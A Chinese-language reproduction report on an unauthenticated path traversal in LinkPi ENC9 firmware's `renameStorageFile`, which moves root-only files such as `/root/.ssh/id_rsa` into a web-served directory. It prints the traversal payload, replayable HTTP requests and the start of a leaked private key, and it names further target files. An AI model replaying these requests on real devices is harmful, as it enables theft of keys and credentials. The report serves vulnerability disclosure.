# VULN-relay-renamestorage-oldname-traversal —— LinkPi ENC9 20260930 `/link/relay.php` → `Link\Ctx\Root::renameStorageFile` 未认证 `oldName` 路径穿越（任意文件移入 `/root/usb` → `/files/` 未认证读回，泄露设备 SSH 私钥 `/root/.ssh/id_rsa`）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC9（HI3531DV100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:a572156534f3592c827fc088c307444e556412af618bf33ae65fdb1bca201386`）
- 发现来源：本轮新挖掘（`/link/webflex/link/ctx/root.php` 的存储文件操作复核；同一层级
  `dir` / `newName` 有校验、`oldName` 没有）
- 漏洞组件：
  - 入口：`/link/webflex/link/relay.php`（未认证反射派发器，把请求 JSON 的 `url` 派发到任意
    `Link\Ctx\*` 方法、`data` 作为唯一参数）
  - sink：`/link/webflex/link/ctx/root.php` 的 `Link\Ctx\Root::renameStorageFile()`（第 293–312 行）
- 根因：`renameStorageFile()` 对 `dir` 走 `resolveUsbPath()`（拒绝 `..`），对 `newName` 检查
  `/`、`\`、`..`，却把 **`oldName` 原样拼进路径**：

  ```php
  $dir     = $this->resolveUsbPath($param['dir']);   // 拒绝 '..'
  $oldName = $param['oldName'];                       // ← 无任何校验
  $newName = $param['newName'];                       // 拒绝 '/', '\', '..'
  $oldPath = $dir . '/' . $oldName;                   // /root/usb/../../root/.ssh/id_rsa
  $newPath = $dir . '/' . $newName;
  if (!file_exists($oldPath)) ...
  if (!rename($oldPath, $newPath)) ...
  ```

  `oldName` 里的 `../../` 逃出 `/root/usb`，`rename()` 以 **root**（php-fpm `-R`）把任意文件
  搬进 `/root/usb/`；nginx 的 `location /files/ { alias /root/usb/; autoindex on; }`
  又把该目录**未认证**地挂到 Web 端口 80 上。于是「移动」即「读取」：任何 root 可读的文件
  （`/root/.ssh/id_rsa`、`/usr/local/etc/ssh_host_*_key`、`/etc/openvpn/*.key`、
  `/var/spool/cron/crontabs/root` …）都能一步搬出来再读走。
- 触发：未认证 `POST /link/relay.php`，JSON body
  `{"url":"root/renameStorageFile","data":{"dir":"","oldName":"../../root/.ssh/id_rsa","newName":"<probe>.key"}}`
- 可观察现象（对照 → 触发，本次实测）：
  - 对照 1：`GET /dashboard.php` → **302** `/login.php`（Web UI 有会话门）
  - 对照 2：触发前 `GET /files/<probe>.key` → **404**
  - 对照 3：同方法把 `..` 放进 `dir` → `{"status":"error","msg":"参数错误"}`（守卫存在）
  - 对照 4：同方法用不存在的 `oldName` → `{"status":"error","msg":"文件不存在"}`
  - 触发：`oldName="../../root/.ssh/id_rsa"` → **200** `{"status":"success","msg":"重命名成功"}`
  - 读回：`GET /files/<probe>.key` → **200**，`-----BEGIN RSA PRIVATE KEY-----`
    `MIIEowIBAAKCAQEA3+zAQM59PJyh…`（2048-bit 设备 SSH 身份私钥，固件里为 0600 root-only）
  - 读回：`GET /files/`（autoindex JSON）列出 `<probe>.key`
  - 对照 5：触发后 `GET /dashboard.php` → 仍 302（Web 层其余功能不受影响）
- 证据：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`（102 帧）、
  `poc/VULN-relay-renamestorage-oldname-traversal.py`、本报告
- 估计严重度：CWE-22（路径穿越）/ CWE-23（相对路径穿越）→ 未认证任意文件读取 + 移动，
  CVSS 3.1 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N` = **8.2**
  （C:H = 可读取 root-only 私钥/口令材料；I:L = 原文件被搬离原位置；不依赖会话）

## 2. 前置条件与边界

- 需要的配置：**无**（出厂 `service.json` php/nginx 默认开启；`/root/usb` 目录由
  `init/filesystem.sh` 建，nginx `/files/` alias 默认存在）。
- 触发条件：能访问 Web 端口 80；`relay.php` 在 web root 下，nginx `location ~\.php$` 可达。
- 不需要：不需要会话、不需要 Digest、不需要任何凭据、不需要 U 盘插入。
- 影响边界：
  - **读**：把目标文件搬进 `/root/usb` 后经 `/files/<name>` 直接下载（本报告用
    `/root/.ssh/id_rsa` 实证）。
  - **移**：被搬走的文件离开原位置（同一 `rename()`），因此 `I:L`；用本方法**无法**还原
    （`newName` 禁止 `/` 与 `..`，还原需要另一条路径）。
  - 不能直接写入 webroot：`$newPath` 永远是 `$dir ./ $newName`，`$dir` 被 `resolveUsbPath()`
    固定在 `/root/usb`，`newName` 又禁止 `/`、`..`。因此本条目**不是** RCE 链；它与
    `VULN-relay-updaterecordfilesname-traversal-rce`（`updateRecordFilesName` 的 `newName`
    穿越把目录移进 webroot 得 RCE）是**同文件不同方法、不同方向**的两个缺陷。
- 本轮实测只在一次性实验室容器内进行（每次 `docker run` 新容器；被搬走的 `/root/.ssh/id_rsa`
  随容器销毁），未在真机上复现。
- 该 `root.php` 文件在 ENC1 / ENC2 / ENC9 的 20260930 固件里字节完全一致
  （sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`），
  是同源代码面的缺陷；上一轮 ENC1/ENC2 报告把 `renameStorageFile` 归到「都走
  `resolveUsbPath()`，会拒绝 `..`」一栏（实际只覆盖了 `dir`，漏了 `oldName`）。本轮按 ENC9
  交付并在此更正该结论。
- 未测：把 `/usr/local/etc/ssh_host_*_key`、`/etc/openvpn/*.key`、
  `/var/spool/cron/crontabs/root` 等一并搬出（同一原语，不重复取证）；真机上的 USB 挂载点
  行为（容器里 `/root/usb` 为本地目录）。

## 3. 复现环境

- 固件/镜像（ENC9 20260930）：
  - 固件 zip `rootfs-enc9-20260930.zip` sha256
    `362cfdb2ad10af2eacaa325f30bf19c2be4646ba7dccc25f3231bb6288825379`；
    `rootfs.img` sha256 `da42a896ea42d559af26af657b9f21b8cfc424b584b3d6ed11f3da002357bb36`
  - 镜像 `linkpi-enc9:20260930`，digest `sha256:a572156534f3592c827fc088c307444e556412af618bf33ae65fdb1bca201386`
  - `docker run -itdP` 只发布 80/tcp；nginx/1.22.1、PHP/8.0.28、php-fpm `-R`（root）
- 源码要点（固件原始文件，未修改）：
  - `link/webflex/link/relay.php`：反射调用 `Link\Ctx\*`，无 `session.php` include
  - `link/webflex/link/ctx/root.php` 第 227–235 行 `resolveUsbPath()`（拒绝 `..`）
  - 同文件第 293–312 行 `renameStorageFile()`（`oldName` 无校验，第 303 行拼 `$dir.'/'.$oldName`）
  - nginx `web.conf`：`location /files/ { alias /root/usb/; autoindex on; autoindex_format json; }`
  - 镜像内 `/root/.ssh/id_rsa` 为 0600 root-only 的 2048-bit RSA 私钥（`BEGIN RSA PRIVATE KEY`）

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc9_20260930 <image>
PORT=$(docker port linkpi_enc9_20260930 80/tcp | sed 's/.*://')
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-renamestorage-oldname-traversal.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-renamestorage-oldname-traversal \
    --capture-port "$PORT" --iface lo0 --update-manifest
# 末行 REPRO_VERIFY: PASS
```

PoC 发出的 8 个请求（均带 `X-Repro-Nonce`）：

| # | 方法/路径 | 结果 |
|---|---|---|
| 1 | `GET /dashboard.php` | 302 `/login.php`（对照：会话门存在） |
| 2 | `GET /files/<probe>.key` | 404（对照：触发前不存在） |
| 3 | `POST /link/relay.php` `root/renameStorageFile`，`dir="../.."` | 200 `{"status":"error","msg":"参数错误"}`（对照：`dir` 的守卫有效） |
| 4 | `POST /link/relay.php` `root/renameStorageFile`，`oldName="no_such_<hex>"` | 200 `{"status":"error","msg":"文件不存在"}`（对照） |
| 5 | `POST /link/relay.php` `root/renameStorageFile`，`oldName="../../root/.ssh/id_rsa"` | 200 `{"status":"success","msg":"重命名成功"}`（触发） |
| 6 | `GET /files/<probe>.key` | 200 `-----BEGIN RSA PRIVATE KEY-----`（读回） |
| 7 | `GET /files/` | 200，JSON 列表含 `<probe>.key`（读回） |
| 8 | `GET /dashboard.php` | 仍 302（对照：Web 层未受影响） |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=d8057676d60add6c803d5705d483e481; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /files/<probe>.key` → 404

```http
GET /files/rn_376e8ecf.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：对照：同方法把 `..` 放进 `dir` → 拒绝（`resolveUsbPath` 守卫存在）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 120
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "../..", "oldName": "root/.ssh/id_rsa", "newName": "rn_376e8ecf.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=895873c98fc7219ad187e0748a5382e9; path=/

{
    "data": "",
    "status": "error",
    "msg": "参数错误"
}
```

### 第 4 步：对照：不存在的 `oldName` → 文件不存在

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 115
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "no_such_d570bfc7", "newName": "rn_376e8ecf.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=0eafce7212c31dbb806a9a9f1fe5067c; path=/

{
    "data": "",
    "status": "error",
    "msg": "文件不存在"
}
```

### 第 5 步：触发：未认证 `POST /link/relay.php` → `root/renameStorageFile`，`oldName=../../root/.ssh/id_rsa`（穿越）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 121
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close

{"url": "root/renameStorageFile", "data": {"dir": "", "oldName": "../../root/.ssh/id_rsa", "newName": "rn_376e8ecf.key"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e8e236397e10e6f234a67fb601ad1364; path=/

{
    "data": "",
    "status": "success",
    "msg": "重命名成功"
}
```

### 第 6 步：读回：`GET /files/<probe>.key` → 200，设备 SSH 私钥

```http
GET /files/rn_376e8ecf.key HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

-----BEGIN RSA PRIVATE KEY-----
MIIEowIBAAKCAQEA3+zAQM59PJyhRqF3GZtFUoKTnpEyOLEQm/XtxIzwWpX9aSCD
QB7ON5OlAdrZ/XE8apnessycLKU7Y5aMjM6PnojHBdBVwL4aJSAW/EtqzXlTqKEV
McnXoMX5/uUtdaVbo+LdVtJYUCGEhfXRObHa4ntGMBZSA4iOJiHnBGaq8SY6Xu9O
hdR8QeLYGenU/aOaGqkLZmEWJ4IW2mVn3xxHTjnPtP4qIc8LycURucsMsYDD8paV
8I/rtN+0YmnD1cj4i6TI/jpSul/i…
```

### 第 7 步：读回：`GET /files/`（autoindex）已列出 `<probe>.key`

```http
GET /files/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"rn_376e8ecf.key", "type":"file", "mtime":"Fri, 25 Oct 2019 01:40:13 GMT", "size":1675 }
]
```

### 第 8 步：对照：触发后 `GET /dashboard.php` → 仍 302（Web 层不受影响）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-3b2dcbfff7ab8877adcd3549
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=1a3d534affc87d78b0b67008366a6b97; path=/
Location: /login.php
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-relay-renamestorage-oldname-traversal.pcap`：**102 帧**；sha256
  `e9c99a4b43d8333baab9a6e339ec31f5f12161617c37ff001e3c97c97efc7fc6`
- nonce：`RV-3b2dcbfff7ab8877adcd3549`（`MANIFEST.json` 同名；PCAP 原始字节含该
  `X-Repro-Nonce` 头，等于本次 PoC 给出的带 nonce 请求数，证明抓包来自本次运行）
- 抓包：iface `lo0`，filter `tcp port 57432`（宿主发布端口）
- `tshark` 复核：8 个 HTTP 请求、8 个响应，全部成对（逐条报文见上节）

### 5.2 关键响应（摘录）

- 触发响应：`{"data": "", "status": "success", "msg": "重命名成功"}`
- 读回响应（`GET /files/<probe>.key`）：`-----BEGIN RSA PRIVATE KEY-----`
  `MIIEowIBAAKCAQEA3+zAQM59PJyh…`（完整 1.6 KB 私钥由 `/files/` 原样返回）
- 对照响应（`dir` 带 `..`）：`{"data": "", "status": "error", "msg": "参数错误"}`
- 对照响应（`oldName` 不存在）：`{"data": "", "status": "error", "msg": "文件不存在"}`

## 6. 对照与判定标准

| 步骤 | 内容 | 期望 | 实测 |
|---|---|---|---|
| 对照 1 | 未登录 `GET /dashboard.php` | 302 `/login.php` | 302 `/login.php` |
| 对照 2 | 触发前 `GET /files/<probe>.key` | 404 | 404 |
| 对照 3 | `dir` 带 `..` 调 `renameStorageFile` | 拒绝 | 200 `status=error msg=参数错误` |
| 对照 4 | 不存在的 `oldName` | 拒绝 | 200 `status=error msg=文件不存在` |
| 触发 | `oldName="../../root/.ssh/id_rsa"` | 成功 | 200 `status=success msg=重命名成功` |
| 读回 1 | `GET /files/<probe>.key` | 200 + 私钥内容 | 200 + `BEGIN RSA PRIVATE KEY` |
| 读回 2 | `GET /files/` 列表 | 含 `<probe>.key` | 含 `<probe>.key` |
| 对照 5 | 触发后 `GET /dashboard.php` | 仍 302 | 302 |

判定：**PASS**（对照组把「`dir` 校验有效」与「`oldName` 未校验」的差异单独钉住；
`GET /dashboard.php` 的 302 证明整个链条未认证）。

## 7. 没测 / 未成功的部分（如实边界）

- 未测真机（容器内 `/root/usb` 是本地目录，真机上是挂载的 U 盘或本地分区）。
- 未测把 `/usr/local/etc/ssh_host_*_key`、`/etc/openvpn/*.key`、
  `/var/spool/cron/crontabs/root` 等其它 root-only 文件搬出（同一原语，未重复取证）。
- 未能用本方法把文件**还原**回原位置（`newName` 禁止 `/` 与 `..`）；实验室容器一次性销毁，
  未评估在真机上搬走 `/root/.ssh/id_rsa` 对 SSH 登录的实际影响。
- 未评估「移动目录」的情形（`rename()` 对目录同样生效，例如把 `/link/webflex` 整目录搬走
  属破坏性测试，本轮未做）。
- 未做来源地址（`REMOTE_ADDR`）取证：该接口不返回客户端地址；pcap 显示请求经 Docker 发布
  端口进入容器（宿主侧 `127.0.0.1:<port>`）。

## 8. 参考

- 同入口的其它 `Link\Ctx\Root` 缺陷：`VULN-relay-updaterecordfilesname-traversal-rce`
  （`updateRecordFilesName` 的 `newName` 穿越 → 目录移入 webroot → RCE）、
  `VULN-relay-ctx-cmdinj-multi`（`Root::delRecordFile` / `changeFacType` / `setColorMode` /
  `setInputEdidConf` / `setOutputEdidConf` / `delCustomEdid` / `addCustomEdid` 等命令注入）。
- 固件原始文件：`link/webflex/link/ctx/root.php`
  （sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`）、
  `link/webflex/link/relay.php`、`usr/nginx/conf/web.conf`。
